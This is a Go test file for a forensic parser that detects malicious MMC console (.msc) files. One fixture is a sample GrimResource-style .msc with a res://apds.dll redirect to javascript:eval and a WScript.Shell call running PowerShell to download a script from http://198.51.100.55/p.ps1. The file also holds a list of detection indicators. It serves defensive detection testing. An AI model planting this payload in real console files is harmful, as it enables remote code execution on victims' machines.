package mmcconsole

import (
	"encoding/binary"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"unicode/utf16"

	"tracefall/internal/model"
	"tracefall/internal/parsers"
)

func TestDetectAndConfirmContent(t *testing.T) {
	p := New()
	if p.Name() != "mmcconsole@1" {
		t.Fatalf("Name() = %q, want mmcconsole@1", p.Name())
	}
	if p.ArtifactType() != model.ArtifactMMCConsole {
		t.Fatalf("ArtifactType() = %q, want %q", p.ArtifactType(), model.ArtifactMMCConsole)
	}

	if !p.Detect("Users/alice/Downloads/admin.msc") {
		t.Error("Detect(.msc) = false, want true")
	}
	if !p.Detect("Windows/System32/SERVICES.MSC") {
		t.Error("Detect(.MSC) = false, want true")
	}
	for _, bad := range []string{"", "dir/", "._admin.msc", "admin.xml", "admin.msi"} {
		if p.Detect(bad) {
			t.Errorf("Detect(%q) = true, want false", bad)
		}
	}

	utf8Header := []byte(`<?xml version="1.0"?><MMC_ConsoleFile ConsoleVersion="3.0" ProgramMode="UserSDI">`)
	if !p.ConfirmContent(utf8Header) {
		t.Error("ConfirmContent(UTF-8 MMC) = false, want true")
	}

	utf16Header := encodeUTF16LEWithBOM(`<?xml version="1.0"?><MMC_ConsoleFile ConsoleVersion="3.0">`)
	if !p.ConfirmContent(utf16Header) {
		t.Error("ConfirmContent(UTF-16LE MMC) = false, want true")
	}

	if p.ConfirmContent([]byte(`<?xml version="1.0"?><Task version="1.2"></Task>`)) {
		t.Error("ConfirmContent(Task XML) = true, want false")
	}
	if p.ConfirmContent([]byte("short")) {
		t.Error("ConfirmContent(short) = true, want false")
	}
}

func TestGrimResourceMalformedInnerHTML(t *testing.T) {
	// Malformed unescaped HTML tags & ampersands inside <String> break strict XML
	// decoding, exercising the tolerant parser path.
	maliciousMSC := `<?xml version="1.0"?>
<MMC_ConsoleFile ConsoleVersion="3.0" ProgramMode="UserSDI">
  <Favorites>
    <Favorite Name="View" Path="res://C:\Windows\System32\apds.dll/redirect.html?target=https://cdn.example.test/stage#javascript:eval(atob('YWxlcnQoMSk='))"/>
  </Favorites>
  <StringTables>
    <StringTable>
      <GUID>{71E5B33E-1064-11D2-808F-0000F875A9CE}</GUID>
      <Strings>
        <String ID="1" Refs="1">Console Root</String>
        <String ID="3" Refs="1">res://apds.dll/redirect.html?target=javascript:eval(String.fromCharCode(118,97,114))&<img src=x onerror="var x = new ActiveXObject('MSXML2.DOMDocument'); x.transformNode(xsl); var s = new ActiveXObject('WScript.Shell'); s.Run('powershell.exe -c iwr http://198.51.100.55/p.ps1');"></String>
        <String ID="4" Refs="1"><msxsl:script language="JScript">var d = "DotNetToJScript";</msxsl:script></String>
      </Strings>
    </StringTable>
  </StringTables>
</MMC_ConsoleFile>`

	p := writeTempFile(t, "triage.msc", []byte(maliciousMSC))
	res, err := New().ParseWithContext(p, parsers.ParseContext{
		EvidencePath: "Users/alice/Downloads/triage.msc",
	})
	if err != nil {
		t.Fatalf("ParseWithContext failed: %v", err)
	}
	if len(res.Events) != 1 {
		t.Fatalf("got %d events, want 1", len(res.Events))
	}

	ev := res.Events[0]
	if ev.EventType != model.EventMMCConsole {
		t.Errorf("EventType = %q, want %q", ev.EventType, model.EventMMCConsole)
	}
	if ev.ArtifactType != model.ArtifactMMCConsole {
		t.Errorf("ArtifactType = %q, want %q", ev.ArtifactType, model.ArtifactMMCConsole)
	}
	if ev.User != "alice" {
		t.Errorf("User = %q, want alice", ev.User)
	}

	assertExtraEq(t, ev.Extra, "xml_parse_mode", "tolerant")
	assertExtraEq(t, ev.Extra, "grimresource_detected", "true")
	assertExtraEq(t, ev.Extra, "xslt_abuse_detected", "true")
	assertExtraEq(t, ev.Extra, "string_table_hits", "2")
	assertExtraEq(t, ev.Extra, "console_version", "3.0")

	for _, ind := range []string{
		"apds.dll", "res://", "javascript:", "eval", "transformNode",
		"WScript.Shell", "ActiveXObject", "powershell", "DotNetToJScript",
		"fromCharCode", "atob",
	} {
		assertExtraContains(t, ev.Extra, "script_indicators", ind)
	}
	assertExtraContains(t, ev.Extra, "urls", "http://198.51.100.55/p.ps1")
	assertExtraContains(t, ev.Extra, "urls", "res://apds.dll/redirect.html")
	if ev.Extra["payload_preview"] == "" {
		t.Error("expected non-empty payload_preview")
	}
	if len(ev.Extra["payload_preview"]) > maxPayloadPreview {
		t.Errorf("payload_preview len %d exceeds %d", len(ev.Extra["payload_preview"]), maxPayloadPreview)
	}
}

func TestUTF16LEConsoleFile(t *testing.T) {
	msc := `<?xml version="1.0"?>
<MMC_ConsoleFile ConsoleVersion="3.0" ProgramMode="Author">
  <StringTables>
    <StringTable>
      <Strings>
        <String ID="10" Refs="1">apds.dll/redirect.html#javascript:eval(atob("dGVzdA=="))</String>
      </Strings>
    </StringTable>
  </StringTables>
</MMC_ConsoleFile>`

	p := writeTempFile(t, "utf16.msc", encodeUTF16LEWithBOM(msc))
	res, err := New().Parse(p)
	if err != nil {
		t.Fatalf("Parse(utf16.msc) failed: %v", err)
	}
	if len(res.Events) != 1 {
		t.Fatalf("got %d events, want 1", len(res.Events))
	}
	ev := res.Events[0]
	assertExtraEq(t, ev.Extra, "grimresource_detected", "true")
	assertExtraEq(t, ev.Extra, "string_table_hits", "1")
	assertExtraContains(t, ev.Extra, "script_indicators", "apds.dll")
	assertExtraContains(t, ev.Extra, "script_indicators", "javascript:")
}

func TestBenignMMCConsole(t *testing.T) {
	benignMSC := `<?xml version="1.0"?>
<MMC_ConsoleFile ConsoleVersion="3.0" ProgramMode="UserSDI">
  <ConsoleFileID>{11111111-2222-3333-4444-555555555555}</ConsoleFileID>
  <StringTables>
    <StringTable>
      <Strings>
        <String ID="1" Refs="1">Console Root</String>
        <String ID="2" Refs="1">Services (Local)</String>
      </Strings>
    </StringTable>
  </StringTables>
</MMC_ConsoleFile>`

	p := writeTempFile(t, "services.msc", []byte(benignMSC))
	res, err := New().Parse(p)
	if err != nil {
		t.Fatalf("Parse(benign) failed: %v", err)
	}
	if len(res.Events) != 1 {
		t.Fatalf("got %d events, want 1", len(res.Events))
	}
	ev := res.Events[0]
	assertExtraEq(t, ev.Extra, "xml_parse_mode", "strict")
	assertExtraEq(t, ev.Extra, "grimresource_detected", "false")
	assertExtraEq(t, ev.Extra, "xslt_abuse_detected", "false")
	assertExtraEq(t, ev.Extra, "string_table_hits", "0")
	if ev.Extra["script_indicators"] != "" {
		t.Errorf("expected empty script_indicators, got %q", ev.Extra["script_indicators"])
	}
}

func TestInvalidMMCRejected(t *testing.T) {
	p := writeTempFile(t, "broken.msc", []byte("not an mmc xml file"))
	if _, err := New().Parse(p); err == nil {
		t.Fatal("expected error for invalid .msc file")
	}
}

// ---------------- Test Helpers ----------------

func writeTempFile(t *testing.T, name string, data []byte) string {
	t.Helper()
	p := filepath.Join(t.TempDir(), name)
	if err := os.WriteFile(p, data, 0o600); err != nil {
		t.Fatalf("write %s: %v", name, err)
	}
	return p
}

func encodeUTF16LEWithBOM(s string) []byte {
	u := utf16.Encode([]rune(s))
	out := make([]byte, 2+len(u)*2)
	out[0], out[1] = 0xFF, 0xFE
	for i, c := range u {
		binary.LittleEndian.PutUint16(out[2+i*2:], c)
	}
	return out
}

func assertExtraEq(t *testing.T, extra map[string]string, key, want string) {
	t.Helper()
	if got := extra[key]; got != want {
		t.Errorf("Extra[%q] = %q, want %q", key, got, want)
	}
}

func assertExtraContains(t *testing.T, extra map[string]string, key, substr string) {
	t.Helper()
	if got := extra[key]; !strings.Contains(got, substr) {
		t.Errorf("Extra[%q] = %q, want substring %q", key, got, substr)
	}
}
